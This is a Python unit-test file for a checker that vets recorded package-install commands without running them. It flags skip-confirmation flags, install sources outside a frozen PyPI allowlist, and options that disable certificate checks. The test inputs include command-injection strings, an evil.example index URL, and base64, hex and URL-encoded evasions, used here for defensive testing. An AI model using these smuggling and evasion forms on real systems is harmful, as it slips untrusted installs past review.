"""B05: skip-confirm flags and unlisted install sources fail. The argv is not run.

The allowlist is frozen in the checker. A record cannot widen it.
Exit 0 does not observe a live boundary trial and does not write a stage.
"""
import base64
import importlib.util
import io
import json
import os
import time
import urllib.parse
from pathlib import Path
import subprocess
import sys
import tempfile
import unittest

ROOT = Path(__file__).resolve().parents[1]
SCRIPT = ROOT / "install_source.py"
spec = importlib.util.spec_from_file_location("install_source", SCRIPT)
install = importlib.util.module_from_spec(spec)
spec.loader.exec_module(install)

PYPI = "https://pypi.org/simple"


def record(argv, **extra):
    document = {"schema_version": "install-source/v2", "argv": argv}
    document.update(extra)
    return json.dumps(document).encode()


def parsed(argv, **extra):
    code, body = install.assess_install_source(record(argv, **extra))
    return code, json.loads(body)


class InstallSourceTest(unittest.TestCase):
    def test_the_frozen_list_is_not_empty(self):
        self.assertEqual(install.FROZEN_SOURCES, (PYPI,))

    def test_skip_confirm_is_rejected_and_not_executed(self):
        code, loaded = parsed(["apt-get", "install", "-y", "python3"])
        self.assertEqual(code, 1)
        self.assertIn({"finding": "skip_confirm", "detail": "-y"}, loaded["findings"])
        self.assertIs(loaded["executed"], False)
        self.assertEqual(loaded["b05_observed"], "NOT_TESTED")
        self.assertEqual(loaded["frozen_sources"], [PYPI])
        self.assertNotIn("evidence_stage", loaded)
        self.assertNotIn("effective_stage", loaded)

    def test_unlisted_index_is_rejected_without_echoing_credentials(self):
        code, loaded = parsed(
            ["pip", "install", "--index-url", "https://user:secret@evil.example/simple", "pkg"],
        )
        self.assertEqual(code, 1)
        self.assertIn({"finding": "unlisted_source", "detail": "https://redacted"}, loaded["findings"])
        self.assertNotIn("secret", json.dumps(loaded))
        self.assertIs(loaded["executed"], False)
        self.assertEqual(loaded["b05_observed"], "NOT_TESTED")

    def test_a_record_cannot_widen_the_allowlist(self):
        raw = json.dumps({
            "schema_version": "install-source/v1",
            "argv": ["pip", "install", "--index-url", "https://evil.example/simple", "pkg"],
            "allowed_sources": ["https://evil.example/simple"],
        }).encode()
        code, body = install.assess_install_source(raw)
        loaded = json.loads(body)
        self.assertEqual(code, 5)
        self.assertEqual(loaded["result"], "INPUT_ERROR")
        self.assertIs(loaded["executed"], False)
        code, loaded = parsed(
            ["pip", "install", "--index-url", "https://evil.example/simple", "pkg"],
            allowed_sources=["https://evil.example/simple"],
        )
        self.assertEqual(code, 5)
        self.assertEqual(loaded["executed"], False)

    def test_listed_source_without_skip_confirm_is_not_a_stage(self):
        code, loaded = parsed(["pip", "install", "--index-url", PYPI, "pkg"])
        self.assertEqual(code, 0)
        self.assertEqual(loaded["findings"], [])
        self.assertEqual(loaded["b05_observed"], "NOT_TESTED")
        self.assertIs(loaded["executed"], False)
        self.assertNotIn("evidence_stage", loaded)
        self.assertNotIn("effective_stage", loaded)

    def test_the_argv_text_is_not_executed(self):
        with tempfile.TemporaryDirectory() as directory:
            marker = Path(directory) / "marker"
            code, loaded = parsed(["pip", "install", f"$(touch {marker})"])
        self.assertEqual(code, 1)
        self.assertIn({"finding": "source_not_observed", "detail": "argv"}, loaded["findings"])
        self.assertIs(loaded["executed"], False)
        self.assertFalse(marker.exists())

    def test_a_frozen_url_does_not_clear_a_widened_trust_or_hidden_yes(self):
        code, loaded = parsed(
            ["pip", "install", "--index-url", PYPI, "--trusted-host", "evil.example", "pkg"],
        )
        self.assertEqual(code, 1)
        self.assertIn({"finding": "trust_widened", "detail": "--trusted-host"}, loaded["findings"])
        self.assertNotIn("evil.example", json.dumps(loaded))
        self.assertEqual(loaded["b05_observed"], "NOT_TESTED")
        self.assertIs(loaded["executed"], False)
        self.assertNotIn("evidence_stage", loaded)
        code, loaded = parsed(
            ["env", "DEBIAN_FRONTEND=noninteractive", "pip", "install", "--index-url", PYPI, "pkg"],
        )
        self.assertEqual(code, 1)
        self.assertIn({"finding": "skip_confirm", "detail": "debian_frontend"}, loaded["findings"])
        self.assertEqual(loaded["b05_observed"], "NOT_TESTED")
        self.assertIs(loaded["executed"], False)
        code, loaded = parsed(
            ["wget", "--no-check-certificate", PYPI],
        )
        self.assertEqual(code, 1)
        self.assertIn({"finding": "trust_widened", "detail": "--no-check-certificate"}, loaded["findings"])
        code, loaded = parsed(
            ["git", "-c", "http.sslVerify=false", "clone", PYPI],
        )
        self.assertEqual(code, 1)
        self.assertIn({"finding": "trust_widened", "detail": "http.sslverify"}, loaded["findings"])
        code, loaded = parsed(["env", "GIT_SSL_NO_VERIFY=1", "pip", "install", "--index-url", PYPI, "pkg"])
        self.assertEqual(code, 1)
        self.assertIn({"finding": "trust_widened", "detail": "git_ssl_no_verify"}, loaded["findings"])
        code, loaded = parsed(
            ["apt-get", "-o", "APT::Get::Assume-Yes=true", "install", "python3"],
        )
        self.assertEqual(code, 1)
        self.assertIn({"finding": "skip_confirm", "detail": "apt::get::assume-yes"}, loaded["findings"])
        with tempfile.TemporaryDirectory() as directory:
            marker = Path(directory) / "marker"
            code, loaded = parsed([
                "pip", "install", "--index-url", PYPI,
                f"pkg; apt-get install -y curl; touch {marker}",
            ])
            self.assertFalse(marker.exists())
        self.assertEqual(code, 1)
        self.assertIn({"finding": "skip_confirm", "detail": "-y"}, loaded["findings"])
        self.assertEqual(loaded["b05_observed"], "NOT_TESTED")
        self.assertIs(loaded["executed"], False)
        code, loaded = parsed([
            "pip", "install", "--index-url", PYPI,
            "sh -c 'DEBIAN_FRONTEND=noninteractive apt-get install curl'",
        ])
        self.assertEqual(code, 1)
        self.assertIn({"finding": "skip_confirm", "detail": "debian_frontend"}, loaded["findings"])
        code, loaded = parsed([
            "pip", "install", "--index-url", PYPI,
            "sh -c 'pip install --trusted-host files.example pkg'",
        ])
        self.assertEqual(code, 1)
        self.assertIn({"finding": "trust_widened", "detail": "--trusted-host"}, loaded["findings"])
        self.assertNotIn("files.example", json.dumps(loaded))
        code, loaded = parsed([
            "pip", "install", "--index-url", PYPI,
            "sh -c 'GIT_SSL_NO_VERIFY=1 pip install pkg'",
        ])
        self.assertEqual(code, 1)
        self.assertIn({"finding": "trust_widened", "detail": "git_ssl_no_verify"}, loaded["findings"])

    def test_an_encoded_flag_or_source_is_still_that_argv(self):
        script = "pip install -y --index-url https://evil.example/simple pkg"
        with tempfile.TemporaryDirectory() as directory:
            marker = Path(directory) / "marker"
            hidden = base64.b64encode(f"{script}; touch {marker}".encode()).decode("ascii")
            code, loaded = parsed(["pip", "install", "--index-url", PYPI, hidden])
            self.assertFalse(marker.exists())
        self.assertEqual(code, 1)
        self.assertIn({"finding": "skip_confirm", "detail": "-y"}, loaded["findings"])
        self.assertIn(
            {"finding": "unlisted_source", "detail": "https://evil.example/simple"},
            loaded["findings"],
        )
        self.assertNotIn(hidden, json.dumps(loaded))
        self.assertIs(loaded["executed"], False)
        self.assertEqual(loaded["b05_observed"], "NOT_TESTED")
        forms = (
            base64.b64encode(script.encode()).decode("ascii"),
            script.encode().hex(),
            "%2D%2Dyes",
            "&#45;&#45;yes",
        )
        for hidden in forms:
            code, loaded = parsed(["pip", "install", "--index-url", PYPI, hidden])
            self.assertEqual(code, 1, hidden)
            self.assertTrue(
                any(item["finding"] == "skip_confirm" for item in loaded["findings"]),
                loaded,
            )
            self.assertNotIn(hidden, json.dumps(loaded))
            self.assertIs(loaded["executed"], False)
        hidden_url = urllib.parse.quote("https://evil.example/simple", safe="")
        code, loaded = parsed(["pip", "install", "--index-url", hidden_url, "pkg"])
        self.assertEqual(code, 1)
        self.assertIn(
            {"finding": "unlisted_source", "detail": "https://evil.example/simple"},
            loaded["findings"],
        )
        self.assertNotIn(hidden_url, json.dumps(loaded))
        trusted = base64.b64encode(b"pip install --trusted-host files.example pkg").decode("ascii")
        code, loaded = parsed(["pip", "install", "--index-url", PYPI, trusted])
        self.assertEqual(code, 1)
        self.assertIn({"finding": "trust_widened", "detail": "--trusted-host"}, loaded["findings"])
        self.assertNotIn("files.example", json.dumps(loaded))
        self.assertNotIn(trusted, json.dumps(loaded))
        frozen = urllib.parse.quote(PYPI, safe="")
        code, loaded = parsed(["pip", "install", "--index-url", frozen, "pkg"])
        self.assertEqual(code, 0)
        self.assertEqual(loaded["findings"], [])
        self.assertEqual(loaded["b05_observed"], "NOT_TESTED")
        self.assertIs(loaded["executed"], False)

    def test_padding_urlsafe_and_hidden_marks_do_not_clear_a_flag(self):
        padded = base64.b64encode(b"--yes").decode("ascii")
        self.assertTrue(padded.endswith("="))
        unpadded = padded.rstrip("=")
        urlsafe = base64.urlsafe_b64encode(b"--yes?").decode("ascii").rstrip("=")
        hidden = base64.b64encode("--y\u200bes".encode()).decode("ascii")
        nested = base64.b64encode(b"%2D%2Dyes").decode("ascii")
        self.assertTrue("-" in urlsafe or "_" in urlsafe)
        for hidden_form in (unpadded, urlsafe, hidden, nested, "--y\u200bes"):
            code, loaded = parsed(["pip", "install", "--index-url", PYPI, hidden_form])
            self.assertEqual(code, 1, hidden_form)
            self.assertTrue(
                any(item["finding"] == "skip_confirm" for item in loaded["findings"]),
                loaded,
            )
            self.assertEqual(loaded["b05_observed"], "NOT_TESTED")
            self.assertNotIn(hidden_form, json.dumps(loaded))

    def test_a_short_find_links_path_is_an_unlisted_source(self):
        for argv in (
            ["pip", "install", "--index-url", PYPI, "-f", "/tmp/untrusted", "pkg"],
            ["pip", "install", "--index-url", PYPI, "-f=/tmp/untrusted", "pkg"],
            ["pip", "install", "--index-url", PYPI, "-f/tmp/untrusted", "pkg"],
        ):
            code, loaded = parsed(argv)
            self.assertEqual(code, 1, argv)
            self.assertIn({"finding": "unlisted_source", "detail": "/tmp/untrusted"}, loaded["findings"])
            self.assertEqual(loaded["b05_observed"], "NOT_TESTED")
            self.assertIs(loaded["executed"], False)
        code, loaded = parsed(["pip", "install", "--index-url", PYPI, "-force-yes", "pkg"])
        self.assertEqual(code, 0)
        self.assertEqual(loaded["findings"], [])
        self.assertEqual(loaded["b05_observed"], "NOT_TESTED")

    def test_a_short_encoded_yes_is_still_skip_confirm(self):
        for hidden in ("LXk=", "LXk", "2d79"):
            code, loaded = parsed(["pip", "install", "--index-url", PYPI, hidden])
            self.assertEqual(code, 1, hidden)
            self.assertIn({"finding": "skip_confirm", "detail": "-y"}, loaded["findings"])
            self.assertNotIn(hidden, json.dumps(loaded))
            self.assertEqual(loaded["b05_observed"], "NOT_TESTED")
            self.assertIs(loaded["executed"], False)

    def test_a_source_option_keeps_its_value_across_argv_elements(self):
        code, loaded = parsed([
            "pip", "install", "--index-url", PYPI, "--find-links", "/tmp/untrusted", "pkg",
        ])
        self.assertEqual(code, 1)
        self.assertIn({"finding": "unlisted_source", "detail": "/tmp/untrusted"}, loaded["findings"])
        self.assertEqual(loaded["b05_observed"], "NOT_TESTED")
        self.assertIs(loaded["executed"], False)
        code, loaded = parsed([
            "pip", "install", "--index-url", PYPI, "--find-links=/tmp/untrusted", "pkg",
        ])
        self.assertEqual(code, 1)
        self.assertIn({"finding": "unlisted_source", "detail": "/tmp/untrusted"}, loaded["findings"])
        hidden_flag = base64.b64encode(b"--find-links").decode("ascii")
        code, loaded = parsed(["pip", "install", "--index-url", PYPI, hidden_flag, "/tmp/untrusted", "pkg"])
        self.assertEqual(code, 1)
        self.assertIn({"finding": "unlisted_source", "detail": "/tmp/untrusted"}, loaded["findings"])
        self.assertNotIn(hidden_flag, json.dumps(loaded))

    def test_an_attached_frozen_source_is_the_frozen_url(self):
        for argv in (
            ["pip", "install", "--index-url=" + PYPI, "pkg"],
            ["pip", "install", "-i" + PYPI, "pkg"],
            ["pip", "install", "-i=" + PYPI, "pkg"],
        ):
            code, loaded = parsed(argv)
            self.assertEqual(code, 0, argv)
            self.assertEqual(loaded["findings"], [])
            self.assertEqual(loaded["b05_observed"], "NOT_TESTED")
            self.assertIs(loaded["executed"], False)
        code, loaded = parsed(["pip", "install", "--index-url=https://evil.example/simple", "pkg"])
        self.assertEqual(code, 1)
        self.assertIn(
            {"finding": "unlisted_source", "detail": "https://evil.example/simple"},
            loaded["findings"],
        )

    def test_many_unique_base64_tokens_finish(self):
        pieces = [base64.b64encode(f"tok{i:05d}".encode()).decode("ascii") for i in range(16000)]
        started = time.monotonic()
        code, loaded = parsed(["pip", "install", "--index-url", PYPI, " ".join(pieces)])
        elapsed = time.monotonic() - started
        self.assertEqual(code, 0)
        self.assertEqual(loaded["findings"], [])
        self.assertEqual(loaded["b05_observed"], "NOT_TESTED")
        self.assertLess(elapsed, 2)

    def test_a_non_string_argv_item_is_an_input_error(self):
        code, loaded = install.assess_install_source(record(["pip", ["install"]]))
        parsed_body = json.loads(loaded)
        self.assertEqual(code, 5)
        self.assertEqual(parsed_body["result"], "INPUT_ERROR")
        self.assertEqual(parsed_body["b05_observed"], "NOT_TESTED")

    def test_cli_exit_codes_match_the_finding(self):
        temp = tempfile.TemporaryDirectory()
        self.addCleanup(temp.cleanup)
        root = Path(temp.name)
        plain = root / "plain.json"
        plain.write_bytes(record(["pip", "install", "--index-url", PYPI, "pkg"]))
        done = subprocess.run(
            [sys.executable, str(SCRIPT), "--record", str(plain)],
            capture_output=True, timeout=20)
        self.assertEqual(done.returncode, 0)
        report = json.loads(done.stdout)
        self.assertEqual(report["b05_observed"], "NOT_TESTED")
        self.assertIs(report["executed"], False)
        found = root / "found.json"
        found.write_bytes(record(["apt-get", "install", "-y", "python3"]))
        hit = subprocess.run(
            [sys.executable, str(SCRIPT), "--record", str(found)],
            capture_output=True, timeout=20)
        self.assertEqual(hit.returncode, 1)
        self.assertIn(
            {"finding": "skip_confirm", "detail": "-y"},
            json.loads(hit.stdout)["findings"],
        )
        bad = root / "bad.json"
        bad.write_bytes(record(["pip", ["install"]]))
        broken = subprocess.run(
            [sys.executable, str(SCRIPT), "--record", str(bad)],
            capture_output=True, timeout=20)
        self.assertEqual(broken.returncode, 5)
        self.assertEqual(json.loads(broken.stdout)["result"], "INPUT_ERROR")
        self.assertEqual(broken.stderr, b"")
        class _Out:
            buffer = io.BytesIO()
        stdout = sys.stdout
        try:
            sys.stdout = _Out()
            nul_code = install.main(["--record", "foo\x00.json"])
            nul_body = sys.stdout.buffer.getvalue()
        finally:
            sys.stdout = stdout
        self.assertEqual(nul_code, 5)
        self.assertEqual(json.loads(nul_body)["result"], "INPUT_ERROR")
        linked = root / "linked.json"
        os.symlink(plain, linked)
        symlink = subprocess.run(
            [sys.executable, str(SCRIPT), "--record", str(linked)],
            capture_output=True, timeout=20)
        self.assertEqual(symlink.returncode, 5)
        self.assertEqual(json.loads(symlink.stdout)["result"], "INPUT_ERROR")
        nested = root / "deep.json"
        nested.write_bytes(b"[" * 100000 + b"]" * 100000)
        deep = subprocess.run(
            [sys.executable, str(SCRIPT), "--record", str(nested)],
            capture_output=True, timeout=20)
        self.assertEqual(deep.returncode, 5)
        self.assertEqual(json.loads(deep.stdout)["result"], "INPUT_ERROR")
        self.assertEqual(deep.stderr, b"")
        missing = subprocess.run(
            [sys.executable, str(SCRIPT), "--record", str(root / "missing.json")],
            capture_output=True, timeout=20)
        self.assertEqual(missing.returncode, 5)
        self.assertEqual(json.loads(missing.stdout)["result"], "INPUT_ERROR")
        if Path("/tmp").is_symlink():
            placed = Path("/tmp") / "install-source-plain-record.json"
            placed.write_bytes(record(["pip", "install", "--index-url", PYPI, "pkg"]))
            self.addCleanup(lambda: placed.unlink(missing_ok=True))
            via_tmp = subprocess.run(
                [sys.executable, str(SCRIPT), "--record", str(placed)],
                capture_output=True, timeout=20)
            self.assertEqual(via_tmp.returncode, 0)
            self.assertEqual(via_tmp.stderr, b"")


if __name__ == "__main__":
    unittest.main()
